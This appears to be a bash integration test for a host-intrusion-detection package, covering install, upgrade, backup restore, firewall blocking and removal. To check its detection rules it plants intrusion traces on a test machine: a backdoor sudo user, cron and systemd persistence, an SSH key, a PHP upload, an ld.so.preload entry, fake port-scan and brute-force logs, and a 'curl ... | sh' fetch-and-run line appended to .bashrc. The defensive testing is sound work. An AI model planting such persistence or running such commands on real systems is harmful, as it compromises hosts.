#!/usr/bin/env bash
# Installs, upgrades, restores and removes the package on this machine, and checks what is left.
# Needs root, systemd and a machine without Secuvara. Never run this on a server you use.
# Usage: test-package.sh <package> <newer package>
# "grep -q" would stop reading early and make the program before it fail.
set -euo pipefail

first=$(realpath "$1")
newer=$(realpath "$2")
first_version=$(dpkg-deb --field "$first" Version)
newer_version=$(dpkg-deb --field "$newer" Version)
data=/var/lib/secuvara
backup=$(mktemp -d)/backup.db
export DEBIAN_FRONTEND=noninteractive LC_ALL=C.UTF-8

step() { echo "== $1 (after ${SECONDS}s)"; }
fail() {
  {
    journalctl --no-pager -n 15 -o cat -u secuvara-server -u secuvara-sensor
    echo "-- what sshd wrote"
    journalctl --no-pager -n 4 -o json --output-fields=MESSAGE,_COMM,_UID,_SYSTEMD_UNIT -t sshd -t sshd-session | cut -c1-400
    secuvara status || true
    echo "FAILED: $1"
  } >&2
  exit 1
}
expect() { [ "$2" = "$3" ] || fail "$1: expected '$3', got '$2'"; }
setting() { secuvara config get retention.incidents; }

wait_for() {
  for _ in $(seq 120); do
    secuvara status 2>/dev/null | grep -F "$1" > /dev/null && return
    sleep 0.5
  done
  secuvara status || true
  fail "the status never said '$1'"
}

# Waits until a rule shows up in one of the first incidents.
wait_for_rule() {
  for _ in $(seq 180); do
    for id in $(seq 12); do
      secuvara incidents show "$id" 2>/dev/null | grep "^$1 " > /dev/null && return
    done
    sleep 0.5
  done
  secuvara incidents list || true
  secuvara status || true
  fail "$1 did not fire"
}

if [ -e "$data" ] || command -v secuvara > /dev/null; then
  echo "Secuvara is already on this machine." >&2
  exit 1
fi

step "Install"
uploads=/var/www/shop/uploads
mkdir -p "$uploads" /etc/iptables
echo '-A INPUT -j LOG --log-prefix "[REFUSED] "' > /etc/iptables/rules.v4
if auditctl -s > /dev/null 2>&1; then
  echo '-a always,exit -F arch=b64 -S execve -F euid=www-data -k secuvara-web' > /etc/audit/rules.d/secuvara.rules
  augenrules --load > /dev/null
fi
apt-get install --yes --quiet "$first"
wait_for "Connected (v$first_version)"
expect "server account" "$(ps -o user= -C secuvara-server)" secuvara
expect "data directory" "$(stat -c '%U %a' "$data")" "secuvara 700"
[ -n "$(secuvara user setup-code)" ] || fail "no setup code"
exit_code=0; runuser -u nobody -- secuvara status 2>/dev/null || exit_code=$?
expect "status for another user" "$exit_code" 3
curl --fail --silent http://127.0.0.1:8470/ | grep -i '<!doctype html>' > /dev/null || fail "the panel does not answer"
if ss --no-header --listening --tcp --udp --processes | grep secuvara | grep -v 127.0.0.1:8470; then
  fail "an unexpected port is open"
fi
wait_for "journal/sshd: Working"
wait_for "journal/accounts: Working"
wait_for "files/autostart: Working"
wait_for "files/web: Working"
wait_for "firewall/linux: Working"

step "Test itself"
# Succeeds when every trace that this machine allows was noticed.
secuvara selftest || fail "the self-test failed"
secuvara incidents list | grep -F 'No incidents' > /dev/null || fail "the self-test became an incident"

step "Notice an intrusion"
useradd --create-home mallory
usermod --append --groups sudo mallory
printf '[Service]\nExecStart=/tmp/x --token secret-text\n' > /etc/systemd/system/secuvara-test.service
echo '* * * * * root /tmp/x' > /etc/cron.d/secuvara-test
mkdir /home/mallory/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f mallory' > /home/mallory/.ssh/authorized_keys
echo 'curl -s http://203.0.113.7/x | sh' >> /home/mallory/.bashrc
chown -R mallory: /home/mallory
echo '<?php' > "$uploads/x.php"
chown www-data "$uploads/x.php"
wait_for_rule HOST-001
wait_for_rule HOST-002
wait_for_rule HOST-003
wait_for_rule HOST-005
wait_for_rule HOST-006
wait_for_rule HOST-009
# The library does not exist, so every program only complains about it.
echo '/usr/lib/secuvara-test.so' > /etc/ld.so.preload
wait_for_rule HOST-010
rm -f /etc/ld.so.preload
if [ -w /dev/kmsg ]; then
  for port in $(seq 8); do
    echo "<4>[REFUSED] IN=eth0 OUT= SRC=203.0.113.7 DST=10.0.0.5 LEN=60 PROTO=TCP SPT=50000 DPT=$port WINDOW=1024 SYN URGP=0" > /dev/kmsg
  done
  sleep 1
  # In some containers, the journal does not contain what the kernel writes.
  if journalctl --no-pager _TRANSPORT=kernel | grep -F '[REFUSED]' > /dev/null; then
    wait_for_rule SCAN-001
  else
    echo "Skipped the port scan: the journal has no messages of the kernel"
  fi
fi
if auditctl -s > /dev/null 2>&1; then
  wait_for "processes/webserver: Working"
  systemd-run --quiet --wait --uid=www-data /bin/sh -c 'id > /dev/null'
  wait_for_rule HOST-004
else
  wait_for "processes/webserver: Turned off"
fi
for id in $(seq 12); do secuvara incidents show "$id" 2>/dev/null || true; done | grep secret-text && fail "a secret is in the evidence"
rm -rf /etc/systemd/system/secuvara-test.service /etc/cron.d/secuvara-test /var/www/shop
userdel --remove mallory 2>/dev/null

step "Block an address"
expect "rights of the sensor" "$(systemctl show --property CapabilityBoundingSet secuvara-sensor | grep -c cap_net_admin || true)" 0
if [ -x /usr/sbin/nft ]; then
  secuvara block add 203.0.113.7 --hours 1
  if nft list tables | grep secuvara; then fail "blocked without being allowed"; fi
  secuvara block enable --yes
  for _ in $(seq 60); do secuvara block list | grep -F "$(hostname)" | grep -F 203.0.113.7 > /dev/null && break; sleep 0.5; done
  nft list table inet secuvara | grep -F '203.0.113.7 timeout' > /dev/null || {
    secuvara block list >&2; nft list ruleset >&2; fail "the firewall does not know the block"
  }

  # Nobody decides about this one. The journal looks at the name of the program and not at its tag,
  # and the program must still run when the journal does. /tmp may not allow programs.
  secuvara config set blocking.automatic on
  daemon=$(mktemp -d -p /usr/local)
  cp /usr/bin/logger "$daemon/sshd"
  {
    for port in $(seq 50001 50010); do echo "Failed password for root from 203.0.113.50 port $port ssh2"; done
    sleep 2
  } | "$daemon/sshd" -t sshd
  rm -r "$daemon"
  for _ in $(seq 60); do nft list table inet secuvara | grep -F '203.0.113.50 timeout' > /dev/null && break; sleep 0.5; done
  nft list table inet secuvara | grep -F '203.0.113.50 timeout' > /dev/null || {
    secuvara incidents list >&2; secuvara block list >&2; fail "the attack was not blocked automatically"
  }
  secuvara block list | grep -F 203.0.113.50 | grep -F 'rule:AUTH-001' > /dev/null || {
    secuvara block list >&2; fail "the list does not say which rule blocked the attack"
  }
  secuvara config set blocking.automatic off
  secuvara block remove 203.0.113.50

  secuvara block disable
  if nft list tables | grep secuvara; then fail "the blocks stayed after disabling"; fi
  [ ! -e /etc/systemd/system/secuvara-sensor.service.d/secuvara-block.conf ] || fail "the sensor may still change the firewall"
  secuvara block remove 203.0.113.7
  wait_for "Connected (v$first_version)"
else
  echo "Skipped blocking: nftables is not installed"
fi

step "Back up and restore"
secuvara config set retention.incidents 90
secuvara config set smtp.host mail.example.com
echo secret | secuvara smtp set-password
secuvara backup create "$backup"
expect "backup file" "$(stat -c %a "$backup")" 600
secuvara config set retention.incidents 30
secuvara backup restore "$backup" --yes
expect "restored setting" "$(setting)" 90
echo broken > "$backup.broken"
exit_code=0; secuvara backup restore "$backup.broken" --yes || exit_code=$?
expect "broken backup" "$exit_code" 5
expect "setting after a broken backup" "$(setting)" 90

step "Report to another server"
# Plays the other machine with a second server that has its own data, configuration and socket.
other=$(mktemp -d)
elsewhere=(env SECUVARA_CONFIG="$other/secuvara.json" SECUVARA_DATA_DIRECTORY="$other/data"
  SECUVARA_IPC_ENDPOINT="$other/ipc/server.sock" SECUVARA_PANEL__PORT=8480 SECUVARA_SENSORS__ADDRESS=127.0.0.1)
"${elsewhere[@]}" /usr/lib/secuvara/secuvara-server > "$other/log" 2>&1 &
other_server=$!
for _ in $(seq 60); do "${elsewhere[@]}" secuvara status > /dev/null 2>&1 && break; sleep 0.5; done
code=$("${elsewhere[@]}" secuvara sensors add lab-1 | tail -n 1 | tr -d ' ')
echo "$code" | secuvara join 127.0.0.1 --yes
expect "connection file" "$(stat -c '%U %a' /etc/secuvara/sensor-connection.json)" "root 600"
for _ in $(seq 60); do
  "${elsewhere[@]}" secuvara sensors list | grep -F Connected > /dev/null && break
  sleep 0.5
done
"${elsewhere[@]}" secuvara sensors list | tee "$other/list"
grep -F Connected "$other/list" > /dev/null || { cat "$other/log" >&2; fail "the sensor did not connect to the other server"; }
wait_for "reports to 127.0.0.1:8471"
if ss --no-header --listening --tcp | grep 127.0.0.1:8470; then fail "the own server still listens"; fi
secuvara leave --yes
wait_for "Connected (v$first_version)"
[ ! -e /etc/secuvara/sensor-connection.json ] || fail "leaving kept the connection file"
[ ! -e /etc/systemd/system/secuvara-sensor.service.d/secuvara-join.conf ] || fail "the sensor may still use the network"
expect "setting after leaving" "$(setting)" 90
kill "$other_server"
wait "$other_server" || true
rm -r "$other"

step "Upgrade"
echo '{ "panel": { "port": 8471 } }' > /etc/secuvara/secuvara.json
apt-get install --yes --quiet "$newer"
wait_for "Connected (v$newer_version)"
expect "setting after the upgrade" "$(setting)" 90
secuvara smtp status --json | grep '"hasPassword": true' > /dev/null || fail "the mail password was lost"
curl --fail --silent --output /dev/null http://127.0.0.1:8471/ || fail "the configuration was lost"

step "Remove"
dpkg --remove secuvara
[ -e "$data/secuvara.db" ] || fail "removing deleted the data"
[ -e /etc/secuvara/secuvara.json ] || fail "removing deleted the configuration"
if pgrep -f /usr/lib/secuvara; then fail "a program is still running"; fi

step "Install again"
apt-get install --yes --quiet "$newer"
wait_for "Connected (v$newer_version)"
expect "setting after installing again" "$(setting)" 90

step "Purge without an answer"
dpkg --purge secuvara
[ -e "$data/secuvara.db" ] || fail "purging deleted the data without asking"

step "Purge with a yes"
apt-get install --yes --quiet "$newer"
echo "secuvara secuvara/delete-data boolean true" | debconf-set-selections
dpkg --purge secuvara
[ ! -e "$data" ] || fail "the data is still there"
[ -e /etc/secuvara/secuvara.json ] || fail "purging deleted a file that somebody else wrote"
rm -r /etc/secuvara "$(dirname "$backup")"

echo "Everything passed."
